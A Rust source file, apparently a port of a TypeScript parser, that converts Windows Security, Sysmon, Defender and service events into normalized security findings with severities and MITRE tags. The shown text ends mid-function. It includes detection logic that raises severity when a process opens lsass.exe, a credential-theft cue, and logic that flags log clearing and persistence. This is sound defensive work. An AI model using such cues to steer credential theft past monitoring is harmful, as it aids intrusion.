//! Windows event log parser (`WindowsEventLogParser.ts`):
//! reads security-relevant Windows events across 6 providers:
//! - `Microsoft-Windows-Security-Auditing` (4624 interactive/RDP/explicit, 4625, 4647, 4648, 4688,
//!   4697-4702, 4719, 4720-4781, 4771, and a domain controller's own: see [`directory`]),
//! - `Microsoft-Windows-Eventlog` (1102 Security cleared, 104 System cleared),
//! - `Service Control Manager` (7045 service installed, 7040 service disabled),
//! - `Microsoft-Windows-Sysmon` (1-4, 6-29),
//! - `Microsoft-Windows-Windows Defender` (1006-1008, 1015, 1116-1119, 1121-1122, 5001, 5007,
//!   5010, 5012),
//! - `Microsoft-Windows-PowerShell` (4104 warning/level-3 suspicious script block).

mod directory;

use serde_json::{Map, Value};

use super::format::SecurityLogFormat;
use super::helpers::{file_name_of_path, ProcessReading};
use super::js::{js_lower, js_trim};
use super::log_line::{
    build_log_security_event, cut_text, read_log_host, read_port, read_remote_ip_address,
    LogSecurityEventInput, SecurityLogLine,
};
use super::ocsf::OcsfSeverity;
use super::windows_record::{read_windows_event_record, WindowsEventRecord};
use super::SecurityLogPrefilterGroup;
use crate::normalized_event::NormalizedEvent;

/// Windows Event Log provider names (`WINDOWS_PROVIDERS`).
pub mod windows_providers {
    pub const SECURITY_AUDITING: &str = "Microsoft-Windows-Security-Auditing";
    pub const EVENT_LOG: &str = "Microsoft-Windows-Eventlog";
    pub const SERVICE_CONTROL_MANAGER: &str = "Service Control Manager";
    pub const SYSMON: &str = "Microsoft-Windows-Sysmon";
    pub const DEFENDER: &str = "Microsoft-Windows-Windows Defender";
    pub const POWER_SHELL: &str = "Microsoft-Windows-PowerShell";
}

const AUTHENTICATION: i32 = 3002;
const AUTHORIZE_SESSION: i32 = 3003;
const ENTITY_MANAGEMENT: i32 = 3004;
const ACCOUNT_CHANGE: i32 = 3001;
const GROUP_MANAGEMENT: i32 = 3006;
const PROCESS_ACTIVITY: i32 = 1007;
const FILE_ACTIVITY: i32 = 1001;
const KERNEL_EXTENSION_ACTIVITY: i32 = 1003;
const MODULE_ACTIVITY: i32 = 1005;
const SCHEDULED_JOB_ACTIVITY: i32 = 1006;
const EVENT_LOG_ACTIVITY: i32 = 1008;
const SCRIPT_ACTIVITY: i32 = 1009;
const DETECTION_FINDING: i32 = 2004;
const NETWORK_ACTIVITY: i32 = 4001;
const DNS_ACTIVITY: i32 = 4003;
const APPLICATION_LIFECYCLE: i32 = 6002;
const REGISTRY_KEY_ACTIVITY: i32 = 201_001;
const REGISTRY_VALUE_ACTIVITY: i32 = 201_002;

/// 4624 logon types that are never kept (network, batch, service, unlock).
pub const NOISY_LOGON_TYPES: [&str; 4] = ["3", "4", "5", "7"];

const PRIVILEGED_WINDOWS_GROUPS: &[&str] = &[
    "administrators",
    "domain admins",
    "enterprise admins",
    "schema admins",
    "account operators",
    "backup operators",
    "server operators",
    "print operators",
    "dnsadmins",
    "group policy creator owners",
    "enterprise key admins",
    "key admins",
    "remote desktop users",
];

const SERVICE_ACCOUNT_NAMES: &[&str] = &[
    "system",
    "local service",
    "network service",
    "anonymous logon",
];
const SERVICE_ACCOUNT_PREFIXES: &[&str] = &["dwm-", "umfd-"];

fn kept_logon_type_words(logon_type: &str) -> Option<&'static str> {
    Some(match logon_type {
        "2" => "at the keyboard",
        "8" => "over the network with a cleartext password",
        "9" => "with new credentials",
        "10" => "over Remote Desktop",
        "11" => "with cached credentials",
        "12" => "over Remote Desktop with cached credentials",
        "13" => "to unlock with cached credentials",
        _ => return None,
    })
}

fn logon_type_words(logon_type: &str) -> &'static str {
    if let Some(words) = kept_logon_type_words(logon_type) {
        return words;
    }
    match logon_type {
        "3" => "over the network",
        "4" => "as a batch job",
        "5" => "as a service",
        "7" => "to unlock",
        _ => "",
    }
}

fn failure_reason_for_code(code: &str) -> Option<&'static str> {
    Some(match code {
        "0xc000006a" => "wrong password",
        "0xc0000064" => "no such user",
        "0xc0000234" => "account locked out",
        "0xc0000072" => "account disabled",
        "0xc000006f" => "outside the allowed hours",
        "0xc0000070" => "not allowed from this workstation",
        "0xc0000071" => "password expired",
        "0xc0000193" => "account expired",
        "0xc0000133" => "clocks out of sync",
        "0xc0000224" => "must change password",
        "0xc000015b" => "logon type not allowed",
        "0xc000005e" => "no logon server available",
        "0xc0000413" => "blocked by the authentication firewall",
        "0x12" => "account disabled, locked out or expired",
        "0x17" => "password expired",
        "0x18" => "wrong password",
        "0x25" => "clocks out of sync",
        _ => return None,
    })
}

fn defender_severity(word: &str) -> OcsfSeverity {
    match word {
        "severe" => OcsfSeverity::Critical,
        "high" => OcsfSeverity::High,
        "moderate" | "medium" => OcsfSeverity::Medium,
        "low" => OcsfSeverity::Low,
        _ => OcsfSeverity::High,
    }
}

#[derive(Default)]
struct WindowsEventReading {
    class_uid: i32,
    class_name: String,
    activity_name: String,
    status_name: String,
    severity: OcsfSeverity,
    message: String,
    principal_user: String,
    principal_host: String,
    principal_ip: String,
    principal_process: String,
    process: Option<ProcessReading>,
    parent_process: Option<ProcessReading>,
    target_user: String,
    target_host: String,
    target_ip: String,
    target_port: i32,
    target_resource: String,
    rule_name: String,
    mitre_tactics: Vec<String>,
    mitre_techniques: Vec<String>,
}

struct WindowsEvent<'a> {
    record: &'a WindowsEventRecord,
    computer: &'a str,
}

impl<'a> WindowsEvent<'a> {
    fn host(&self) -> &'a str {
        if self.computer.is_empty() {
            "Windows"
        } else {
            self.computer
        }
    }

    fn field(&self, name: &str) -> String {
        let value = self.record.data.get(name).map(|s| js_trim(s)).unwrap_or("");
        if value == "-" {
            String::new()
        } else {
            value.to_owned()
        }
    }

    fn first_field(&self, names: &[&str]) -> String {
        for &name in names {
            let value = self.field(name);
            if !value.is_empty() {
                return value;
            }
        }
        String::new()
    }
}

fn is_machine_account(name: &str) -> bool {
    js_trim(name).ends_with('$')
}

fn is_service_account(name: &str) -> bool {
    let lower = js_lower(js_trim(name));
    lower.is_empty()
        || is_machine_account(&lower)
        || SERVICE_ACCOUNT_NAMES.contains(&lower.as_str())
        || SERVICE_ACCOUNT_PREFIXES
            .iter()
            .any(|prefix| lower.starts_with(prefix))
}

fn failure_reason(event: &WindowsEvent<'_>) -> &'static str {
    for field_name in ["SubStatus", "Status", "FailureCode"] {
        let code = js_lower(&event.field(field_name));
        if let Some(reason) = failure_reason_for_code(&code) {
            return reason;
        }
    }
    ""
}

/// `"CN=Bob Smith,OU=Staff,DC=corp,DC=example"` -> `"Bob Smith"` (`commonNameOf`).
pub fn common_name_of(distinguished_name: &str) -> String {
    let value = js_trim(distinguished_name);
    if !value
        .get(..3)
        .is_some_and(|prefix| prefix.eq_ignore_ascii_case("CN="))
    {
        return value.to_owned();
    }
    let bytes = value.as_bytes();
    let mut end = 3usize;
    while end < bytes.len() {
        if bytes[end] == b'\\' {
            end += 2;
            continue;
        }
        if bytes[end] == b',' {
            break;
        }
        end += 1;
    }
    value[3..end.min(value.len())].replace('\\', "")
}

fn defender_path(path: &str) -> String {
    let first = path.split(';').next().unwrap_or("");
    if let Some(underscore) = first.find('_') {
        if underscore < 16 {
            return js_trim(&first[underscore + 1..]).to_owned();
        }
    }
    js_trim(first).to_owned()
}

fn with_domain(user: &str, domain: &str) -> String {
    if !domain.is_empty() && !user.is_empty() && !user.contains('\\') && !user.contains('@') {
        format!("{domain}\\{user}")
    } else {
        user.to_owned()
    }
}

fn proc_path(path: String) -> Option<ProcessReading> {
    Some(ProcessReading {
        path,
        ..ProcessReading::default()
    })
}

fn or_process(path: &str) -> String {
    let name = file_name_of_path(path);
    if name.is_empty() {
        "A process".to_owned()
    } else {
        name
    }
}

fn non_machine_subject(subject: &str) -> String {
    if is_machine_account(subject) {
        String::new()
    } else {
        subject.to_owned()
    }
}

/// Who did it, at the end of a message.
fn by_whom(principal: &str) -> String {
    if principal.is_empty() {
        String::new()
    } else {
        format!(" by {principal}")
    }
}

/// What the keywords of an audited event say when Windows refused what it is about: in words, and
/// as the number that Windows, or NXLog with and without a sign, writes them as.
const AUDIT_FAILURE: [&str; 4] = [
    "audit failure",
    "0x8010000000000000",
    "9218868437227405",
    "9227875636482146",
];

fn was_refused(record: &WindowsEventRecord) -> bool {
    let keywords = js_lower(&record.keywords);
    AUDIT_FAILURE.iter().any(|words| keywords.contains(words))
}

// ---------------------------------------------------------------- Security

fn sign_in_success(event: &WindowsEvent<'_>) -> Option<WindowsEventReading> {
    let logon_type = event.field("LogonType");
    let user = event.field("TargetUserName");
    let how = kept_logon_type_words(&logon_type)?;
    if is_service_account(&user) {
        return None;
    }
    let ip = read_remote_ip_address(&event.field("IpAddress"));
    let workstation = event.field("WorkstationName");
    let display = with_domain(&user, &event.field("TargetDomainName"));
    let from = if ip.is_empty() {
        String::new()
    } else {
        format!(" from {ip}")
    };
    Some(WindowsEventReading {
        class_uid: AUTHENTICATION,
        activity_name: "Logon".to_owned(),
        status_name: "Success".to_owned(),
        severity: OcsfSeverity::Informational,
        message: format!("{display} signed in to {} {how}{from}", event.host()),
        principal_user: user,
        principal_ip: ip,
        principal_host: workstation,
        target_host: event.computer.to_owned(),
        process: proc_path(event.field("ProcessName")),
        ..WindowsEventReading::default()
    })
}

fn sign_in_failure(event: &WindowsEvent<'_>) -> WindowsEventReading {
    let user = event.field("TargetUserName");
    let ip = read_remote_ip_address(&event.field("IpAddress"));
    let reason = failure_reason(event);
    let how = logon_type_words(&event.field("LogonType"));
    let for_user = if user.is_empty() {
        String::new()
    } else {
        format!(
            " for {}",
            with_domain(&user, &event.field("TargetDomainName"))
        )
    };
    let how_part = if how.is_empty() {
        String::new()
    } else {
        format!(" {how}")
    };
    let from_part = if ip.is_empty() {
        String::new()
    } else {
        format!(" from {ip}")
    };
    let reason_part = if reason.is_empty() {
        String::new()
    } else {
        format!(": {reason}")
    };
    WindowsEventReading {
        class_uid: AUTHENTICATION,
        activity_name: "Logon".to_owned(),
        status_name: "Failure".to_owned(),
        severity: OcsfSeverity::Low,
        message: format!(
            "Failed sign-in{for_user} to {}{how_part}{from_part}{reason_part}",
            event.host()
        ),
        principal_user: user,
        principal_ip: ip,
        principal_host: event.field("WorkstationName"),
        target_host: event.computer.to_owned(),
        process: proc_path(event.field("ProcessName")),
        ..WindowsEventReading::default()
    }
}

/// 4647: a person ended their session, at the machine or over Remote Desktop.
fn signed_out(event: &WindowsEvent<'_>) -> Option<WindowsEventReading> {
    let user = event.field("TargetUserName");
    if is_service_account(&user) {
        return None;
    }
    Some(WindowsEventReading {
        class_uid: AUTHENTICATION,
        activity_name: "Logoff".to_owned(),
        status_name: "Success".to_owned(),
        severity: OcsfSeverity::Informational,
        message: format!(
            "{} signed out of {}",
            with_domain(&user, &event.field("TargetDomainName")),
            event.host()
        ),
        principal_user: user,
        target_host: event.computer.to_owned(),
        ..WindowsEventReading::default()
    })
}

fn explicit_credentials(event: &WindowsEvent<'_>) -> Option<WindowsEventReading> {
    let subject = event.field("SubjectUserName");
    let target = event.field("TargetUserName");
    if is_machine_account(&subject) || target.is_empty() {
        return None;
    }
    let server = event.field("TargetServerName");
    let ip = read_remote_ip_address(&event.field("IpAddress"));
    let who = if subject.is_empty() {
        "Someone"
    } else {
        subject.as_str()
    };
    let on_server = if !server.is_empty() && server != "localhost" {
        format!(" on {server}")
    } else {
        String::new()
    };
    Some(WindowsEventReading {
        class_uid: AUTHENTICATION,
        activity_name: "Logon".to_owned(),
        status_name: "Success".to_owned(),
        severity: OcsfSeverity::Informational,
        message: format!(
            "{who} signed in as {}{on_server} with explicit credentials",
            with_domain(&target, &event.field("TargetDomainName"))
        ),
        principal_user: subject,
        principal_ip: ip,
        principal_host: event.computer.to_owned(),
        target_user: target,
        target_host: server,
        process: proc_path(event.field("ProcessName")),
        ..WindowsEventReading::default()
    })
}

fn kerberos_failure(event: &WindowsEvent<'_>) -> WindowsEventReading {
    let user = event.field("TargetUserName");
    let ip = read_remote_ip_address(&event.field("IpAddress"));
    let reason = failure_reason(event);
    let for_user = if user.is_empty() {
        String::new()
    } else {
        format!(" for {user}")
    };
    let from = if ip.is_empty() {
        String::new()
    } else {
        format!(" from {ip}")
    };
    let why = if reason.is_empty() {
        String::new()
    } else {
        format!(": {reason}")
    };
    WindowsEventReading {
        class_uid: AUTHENTICATION,
        activity_name: "Logon".to_owned(),
        status_name: "Failure".to_owned(),
        severity: OcsfSeverity::Low,
        message: format!("Kerberos pre-authentication failed{for_user}{from}{why}"),
        principal_user: user,
        principal_ip: ip,
        target_host: event.computer.to_owned(),
        ..WindowsEventReading::default()
    }
}

fn process_created(event: &WindowsEvent<'_>) -> WindowsEventReading {
    let target = event.field("TargetUserName");
    let subject = event.field("SubjectUserName");
    let user = if target.is_empty() { subject } else { target };
    let path = event.field("NewProcessName");
    let parent = event.field("ParentProcessName");
    let as_user = if user.is_empty() {
        String::new()
    } else {
        format!(" as {user}")
    };
    WindowsEventReading {
        class_uid: PROCESS_ACTIVITY,
        activity_name: "Launch".to_owned(),
        status_name: "Success".to_owned(),
        severity: OcsfSeverity::Informational,
        message: format!("{} started on {}{as_user}", or_process(&path), event.host()),
        principal_user: user,
        principal_host: event.computer.to_owned(),
        principal_process: file_name_of_path(&parent),
        process: Some(ProcessReading {
            path,
            command_line: event.field("CommandLine"),
            ..ProcessReading::default()
        }),
        parent_process: proc_path(parent),
        ..WindowsEventReading::default()
    }
}

fn service_installed(event: &WindowsEvent<'_>) -> WindowsEventReading {
    let name = event.field("ServiceName");
    let path = event.first_field(&["ServiceFileName", "ImagePath"]);
    let subject = event.field("SubjectUserName");
    let named = if name.is_empty() {
        String::new()
    } else {
        format!("\"{name}\" ")
    };
    let path_part = if path.is_empty() {
        String::new()
    } else {
        format!(": {path}")
    };
    WindowsEventReading {
        class_uid: APPLICATION_LIFECYCLE,
        activity_name: "Install".to_owned(),
        status_name: "Success".to_owned(),
        severity: OcsfSeverity::Low,
        message: format!("Service {named}installed on {}{path_part}", event.host()),
        principal_user: non_machine_subject(&subject),
        principal_host: event.computer.to_owned(),
        target_resource: name,
        process: Some(ProcessReading {
            command_line: path,
            ..ProcessReading::default()
        }),
        mitre_tactics: vec!["TA0003".to_owned()],
        mitre_techniques: vec!["T1543.003".to_owned()],
        ..WindowsEventReading::default()
    }
}

fn service_disabled(event: &WindowsEvent<'_>) -> Option<WindowsEventReading> {
    let name = event.first_field(&["param1", "ServiceName"]);
    let new_type = event.first_field(&["param3", "NewStartType"]);
    if !js_lower(&new_type).contains("disabled") {
        return None;
    }
    let named = if name.is_empty() {
        String::new()
    } else {
        format!("\"{name}\" ")
    };
    Some(WindowsEventReading {
        class_uid: APPLICATION_LIFECYCLE,
        activity_name: "Disable".to_owned(),
        status_name: "Success".to_owned(),
        severity: OcsfSeverity::Low,
        message: format!("Service {named}disabled on {}", event.host()),
        principal_host: event.computer.to_owned(),
        target_resource: name,
        ..WindowsEventReading::default()
    })
}

fn scheduled_task(event: &WindowsEvent<'_>, activity: &str, verb: &str) -> WindowsEventReading {
    let task = event.field("TaskName");
    let subject = event.field("SubjectUserName");
    let principal = non_machine_subject(&subject);
    let named = if task.is_empty() {
        String::new()
    } else {
        format!("\"{task}\" ")
    };
    let by = by_whom(&principal);
    let is_create = activity == "Create";
    WindowsEventReading {
        class_uid: SCHEDULED_JOB_ACTIVITY,
        activity_name: activity.to_owned(),
        status_name: "Success".to_owned(),
        severity: if is_create {
            OcsfSeverity::Low
        } else {
            OcsfSeverity::Informational
        },
        message: format!("Scheduled task {named}{verb} on {}{by}", event.host()),
        principal_user: principal,
        principal_host: event.computer.to_owned(),
        target_resource: task,
        mitre_tactics: if is_create {
            vec!["TA0003".to_owned()]
        } else {
            Vec::new()
        },
        mitre_techniques: if is_create {
            vec!["T1053.005".to_owned()]
        } else {
            Vec::new()
        },
        ..WindowsEventReading::default()
    }
}

/// What Windows calls a change of what it audits, by its codes.
const AUDIT_CHANGES: [(&str, &str); 4] = [
    ("%%8448", "successes no longer audited"),
    ("%%8449", "successes audited"),
    ("%%8450", "failures no longer audited"),
    ("%%8451", "failures audited"),
];

fn audit_policy_changed(event: &WindowsEvent<'_>) -> WindowsEventReading {
    let subject = event.field("SubjectUserName");
    let principal = non_machine_subject(&subject);
    let by = by_whom(&principal);
    let codes = event.field("AuditPolicyChanges");
    let changes: Vec<&str> = AUDIT_CHANGES
        .iter()
        .filter(|(code, _)| codes.contains(code))
        .map(|(_, words)| *words)
        .collect();
    let how = if changes.is_empty() {
        String::new()
    } else {
        format!(": {}", changes.join(", "))
    };
    WindowsEventReading {
        class_uid: EVENT_LOG_ACTIVITY,
        activity_name: "Update".to_owned(),
        status_name: "Success".to_owned(),
        severity: OcsfSeverity::Medium,
        message: format!("Audit policy changed on {}{by}{how}", event.host()),
        principal_user: principal,
        principal_host: event.computer.to_owned(),
        target_resource: event.first_field(&["SubcategoryGuid", "CategoryId"]),
        mitre_tactics: vec!["TA0112".to_owned()],
        mitre_techniques: vec!["T1685".to_owned()],
        ..WindowsEventReading::default()
    }
}

fn account_changed(
    event: &WindowsEvent<'_>,
    activity: &str,
    verb: &str,
    severity: OcsfSeverity,
) -> WindowsEventReading {
    let subject = event.field("SubjectUserName");
    let principal = non_machine_subject(&subject);
    let target = event.first_field(&["TargetUserName", "NewTargetUserName"]);
    let named = if target.is_empty() {
        String::new()
    } else {
        format!(
            "{} ",
            with_domain(&target, &event.field("TargetDomainName"))
        )
    };
    let by = by_whom(&principal);
    let is_create = activity == "Create";
    WindowsEventReading {
        class_uid: ACCOUNT_CHANGE,
        activity_name: activity.to_owned(),
        status_name: "Success".to_owned(),
        severity,
        message: format!("Account {named}{verb} on {}{by}", event.host()),
        principal_user: principal,
        principal_host: event.computer.to_owned(),
        target_user: target,
        mitre_tactics: if is_create {
            vec!["TA0003".to_owned()]
        } else {
            Vec::new()
        },
        mitre_techniques: if is_create {
            vec!["T1136".to_owned()]
        } else {
            Vec::new()
        },
        ..WindowsEventReading::default()
    }
}

fn account_locked_out(event: &WindowsEvent<'_>) -> WindowsEventReading {
    let target = event.field("TargetUserName");
    let caller = event.field("TargetDomainName");
    let who = if target.is_empty() {
        "unknown"
    } else {
        target.as_str()
    };
    let from = if caller.is_empty() {
        String::new()
    } else {
        format!(" after failed sign-ins from {caller}")
    };
    WindowsEventReading {
        class_uid: ACCOUNT_CHANGE,
        activity_name: "Lock".to_owned(),
        status_name: "Success".to_owned(),
        severity: OcsfSeverity::Low,
        message: format!("Account {who} locked out on {}{from}", event.host()),
        principal_host: caller,
        target_user: target,
        target_host: event.computer.to_owned(),
        ..WindowsEventReading::default()
    }
}

fn group_membership(event: &WindowsEvent<'_>, added: bool) -> WindowsEventReading {
    let subject = event.field("SubjectUserName");
    let principal = non_machine_subject(&subject);
    let group = event.field("TargetUserName");
    let member = {
        let cn = common_name_of(&event.field("MemberName"));
        if !cn.is_empty() {
            cn
        } else {
            event.field("MemberSid")
        }
    };
    let is_privileged = PRIVILEGED_WINDOWS_GROUPS.contains(&js_lower(&group).as_str());
    let who = if member.is_empty() {
        "A member"
    } else {
        member.as_str()
    };
    let group_label = if group.is_empty() {
        "a group"
    } else {
        group.as_str()
    };
    let by = by_whom(&principal);
    WindowsEventReading {
        class_uid: GROUP_MANAGEMENT,
        activity_name: if added {
            "Add User".to_owned()
        } else {
            "Remove User".to_owned()
        },
        status_name: "Success".to_owned(),
        severity: if added {
            if is_privileged {
                OcsfSeverity::Medium
            } else {
                OcsfSeverity::Low
            }
        } else {
            OcsfSeverity::Informational
        },
        message: format!(
            "{who} {} {group_label} on {}{by}",
            if added { "added to" } else { "removed from" },
            event.host()
        ),
        principal_user: principal,
        principal_host: event.computer.to_owned(),
        target_user: member,
        target_resource: with_domain(&group, &event.field("TargetDomainName")),
        mitre_tactics: if added {
            vec!["TA0003".to_owned()]
        } else {
            Vec::new()
        },
        mitre_techniques: if added {
            vec!["T1098".to_owned()]
        } else {
            Vec::new()
        },
        ..WindowsEventReading::default()
    }
}

fn log_cleared(event: &WindowsEvent<'_>, log_name: &str) -> WindowsEventReading {
    let subject = event.field("SubjectUserName");
    let channel = {
        let ch = event.field("Channel");
        if ch.is_empty() {
            log_name.to_owned()
        } else {
            ch
        }
    };
    let by = if subject.is_empty() {
        String::new()
    } else {
        format!(
            " by {}",
            with_domain(&subject, &event.field("SubjectDomainName"))
        )
    };
    WindowsEventReading {
        class_uid: EVENT_LOG_ACTIVITY,
        activity_name: "Clear".to_owned(),
        status_name: "Success".to_owned(),
        severity: OcsfSeverity::High,
        message: format!("The {channel} log was cleared on {}{by}", event.host()),
        principal_user: subject,
        principal_host: event.computer.to_owned(),
        target_resource: channel,
        mitre_tactics: vec!["TA0005".to_owned()],
        mitre_techniques: vec!["T1070.001".to_owned()],
        ..WindowsEventReading::default()
    }
}

// ---------------------------------------------------------------- Sysmon

fn sysmon_base(event: &WindowsEvent<'_>) -> WindowsEventReading {
    WindowsEventReading {
        principal_host: event.computer.to_owned(),
        principal_user: event.field("User"),
        status_name: "Success".to_owned(),
        ..WindowsEventReading::default()
    }
}

fn wmi_reading(event: &WindowsEvent<'_>, what: &str) -> WindowsEventReading {
    let op = event.field("Operation");
    let name = event.field("Name");
    let verb = if op.is_empty() {
        "changed".to_owned()
    } else {
        format!("{}d", js_lower(&op))
    };
    let suffix = if name.is_empty() {
        String::new()
    } else {
        format!(": {name}")
    };
    let mut r = sysmon_base(event);
    r.class_uid = 0;
    r.class_name = "WMI Activity".to_owned();
    r.activity_name = if op.is_empty() {
        "Create".to_owned()
    } else {
        op
    };
    r.severity = OcsfSeverity::Low;
    r.message = format!("WMI {what} {verb} on {}{suffix}", event.host());
    r.target_resource = event.first_field(&["Name", "Consumer", "Filter"]);
    r.mitre_tactics = vec!["TA0003".to_owned()];
    r.mitre_techniques = vec!["T1546.003".to_owned()];
    r
}

fn sysmon_file_deleted(event: &WindowsEvent<'_>) -> WindowsEventReading {
    let image = event.field("Image");
    let target = event.field("TargetFilename");
    let mut r = sysmon_base(event);
    r.class_uid = FILE_ACTIVITY;
    r.activity_name = "Delete".to_owned();
    r.severity = OcsfSeverity::Informational;
    r.message = format!(
        "{} deleted {target} on {}",
        or_process(&image),
        event.host()
    );
    r.process = proc_path(image);
    r.target_resource = target;
    r
}

fn sysmon_file_blocked(event: &WindowsEvent<'_>, what: &str) -> WindowsEventReading {
    let image = event.field("Image");
    let target = event.field("TargetFilename");
    let mut r = sysmon_base(event);
    r.class_uid = FILE_ACTIVITY;
    r.activity_name = "Create".to_owned();
    r.status_name = "Blocked".to_owned();
    r.severity = OcsfSeverity::Medium;
    r.message = format!("Sysmon blocked {what} on {}: {target}", event.host());
    r.process = proc_path(image);
    r.target_resource = target;
    r
}

fn read_sysmon_low(
    event: &WindowsEvent<'_>,
    image: String,
    mut r: WindowsEventReading,
) -> Option<WindowsEventReading> {
    match event.record.event_id {
        1 => {
            let user = event.field("User");
            let parent = event.field("ParentImage");
            let as_user = if user.is_empty() {
                String::new()
            } else {
                format!(" as {user}")
            };
            r.class_uid = PROCESS_ACTIVITY;
            r.activity_name = "Launch".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!(
                "{} started on {}{as_user}",
                or_process(&image),
                event.host()
            );
            r.principal_process = file_name_of_path(&parent);
            r.process = Some(ProcessReading {
                path: image,
                command_line: event.field("CommandLine"),
                ..ProcessReading::default()
            });
            r.parent_process = Some(ProcessReading {
                path: parent,
                command_line: event.field("ParentCommandLine"),
                ..ProcessReading::default()
            });
        }
        2 => {
            let target = event.field("TargetFilename");
            r.class_uid = FILE_ACTIVITY;
            r.activity_name = "Update".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!(
                "A file's creation time was changed on {}: {target}",
                event.host()
            );
            r.process = proc_path(image);
            r.target_resource = target;
        }
        3 => {
            let dst_ip = event.field("DestinationIp");
            let dst_host = event.field("DestinationHostname");
            let port = read_port(&event.field("DestinationPort"));
            let dest = if dst_host.is_empty() {
                dst_ip.as_str()
            } else {
                dst_host.as_str()
            };
            let port_part = if port > 0 {
                format!(":{port}")
            } else {
                String::new()
            };
            r.class_uid = NETWORK_ACTIVITY;
            r.activity_name = "Open".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!(
                "{} on {} connected to {dest}{port_part}",
                or_process(&image),
                event.host()
            );
            r.principal_ip = read_remote_ip_address(&event.field("SourceIp"));
            r.process = proc_path(image);
            r.target_host = dst_host;
            r.target_ip = read_remote_ip_address(&dst_ip);
            r.target_port = port;
        }
        4 => {
            let state = event.field("State");
            let suffix = if state.is_empty() {
                String::new()
            } else {
                format!(": {state}")
            };
            r.class_uid = 0;
            r.class_name = "Sysmon Service Activity".to_owned();
            r.activity_name = if state.is_empty() {
                "Update".to_owned()
            } else {
                state
            };
            r.severity = OcsfSeverity::Low;
            r.message = format!("Sysmon's state changed on {}{suffix}", event.host());
        }
        6 => {
            let loaded = event.field("ImageLoaded");
            r.class_uid = KERNEL_EXTENSION_ACTIVITY;
            r.activity_name = "Load".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!("Driver loaded on {}: {loaded}", event.host());
            r.target_resource = loaded;
        }
        7 => {
            let loaded = event.field("ImageLoaded");
            let mod_name = file_name_of_path(&loaded);
            let mod_label = if mod_name.is_empty() {
                "a module"
            } else {
                mod_name.as_str()
            };
            r.class_uid = MODULE_ACTIVITY;
            r.activity_name = "Load".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!(
                "{} loaded {mod_label} on {}",
                or_process(&image),
                event.host()
            );
            r.process = proc_path(image);
            r.target_resource = loaded;
        }
        8 => {
            let source = event.field("SourceImage");
            let target = event.field("TargetImage");
            let target_name = file_name_of_path(&target);
            let target_label = if target_name.is_empty() {
                "another process"
            } else {
                target_name.as_str()
            };
            r.class_uid = PROCESS_ACTIVITY;
            r.activity_name = "Inject".to_owned();
            r.severity = OcsfSeverity::Low;
            r.message = format!(
                "{} started a thread in {target_label} on {}",
                or_process(&source),
                event.host()
            );
            r.principal_user = event.first_field(&["SourceUser", "User"]);
            r.principal_process = file_name_of_path(&source);
            r.process = proc_path(target);
        }
        9 => {
            let device = event.field("Device");
            let dev_label = if device.is_empty() {
                "a disk"
            } else {
                device.as_str()
            };
            r.class_uid = FILE_ACTIVITY;
            r.activity_name = "Read".to_owned();
            r.severity = OcsfSeverity::Low;
            r.message = format!(
                "{} read {dev_label} directly on {}",
                or_process(&image),
                event.host()
            );
            r.process = proc_path(image);
            r.target_resource = device;
        }
        10 => {
            let source = event.field("SourceImage");
            let target = event.field("TargetImage");
            let target_name = file_name_of_path(&target);
            let target_label = if target_name.is_empty() {
                "another process"
            } else {
                target_name.as_str()
            };
            let access = event.field("GrantedAccess");
            let access_part = if access.is_empty() {
                String::new()
            } else {
                format!(" (access {access})")
            };
            r.class_uid = PROCESS_ACTIVITY;
            r.activity_name = "Open".to_owned();
            r.severity = if target_name.eq_ignore_ascii_case("lsass.exe") {
                OcsfSeverity::Medium
            } else {
                OcsfSeverity::Informational
            };
            r.message = format!(
                "{} opened {target_label} on {}{access_part}",
                or_process(&source),
                event.host()
            );
            r.principal_user = event.first_field(&["SourceUser", "User"]);
            r.principal_process = file_name_of_path(&source);
            r.process = proc_path(target);
        }
        _ => return None,
    }
    Some(r)
}

fn read_sysmon_high(
    event: &WindowsEvent<'_>,
    image: String,
    mut r: WindowsEventReading,
) -> Option<WindowsEventReading> {
    match event.record.event_id {
        11 => {
            let target = event.field("TargetFilename");
            r.class_uid = FILE_ACTIVITY;
            r.activity_name = "Create".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!(
                "{} created {target} on {}",
                or_process(&image),
                event.host()
            );
            r.process = proc_path(image);
            r.target_resource = target;
        }
        12 => {
            let is_delete = event.field("EventType") == "DeleteKey";
            let target = event.field("TargetObject");
            r.class_uid = REGISTRY_KEY_ACTIVITY;
            r.activity_name = if is_delete { "Delete" } else { "Create" }.to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!(
                "Registry key {} on {}: {target}",
                if is_delete { "deleted" } else { "created" },
                event.host()
            );
            r.process = proc_path(image);
            r.target_resource = target;
        }
        13 => {
            let target = event.field("TargetObject");
            r.class_uid = REGISTRY_VALUE_ACTIVITY;
            r.activity_name = "Set".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!("Registry value set on {}: {target}", event.host());
            r.process = proc_path(image);
            r.target_resource = target;
        }
        14 => {
            let target = event.field("TargetObject");
            r.class_uid = REGISTRY_KEY_ACTIVITY;
            r.activity_name = "Rename".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!("Registry key renamed on {}: {target}", event.host());
            r.process = proc_path(image);
            r.target_resource = target;
        }
        15 => {
            let target = event.field("TargetFilename");
            r.class_uid = FILE_ACTIVITY;
            r.activity_name = "Create".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!("A file stream was created on {}: {target}", event.host());
            r.process = proc_path(image);
            r.target_resource = target;
        }
        16 => {
            r.class_uid = 0;
            r.class_name = "Sysmon Service Activity".to_owned();
            r.activity_name = "Update".to_owned();
            r.severity = OcsfSeverity::Low;
            r.message = format!("Sysmon's configuration changed on {}", event.host());
            r.target_resource = event.field("Configuration");
        }
        17 => {
            let pipe = event.field("PipeName");
            r.class_uid = 0;
            r.class_name = "Pipe Activity".to_owned();
            r.activity_name = "Create".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!(
                "{} created pipe {pipe} on {}",
                or_process(&image),
                event.host()
            );
            r.process = proc_path(image);
            r.target_resource = pipe;
        }
        18 => {
            let pipe = event.field("PipeName");
            r.class_uid = 0;
            r.class_name = "Pipe Activity".to_owned();
            r.activity_name = "Connect".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!(
                "{} connected to pipe {pipe} on {}",
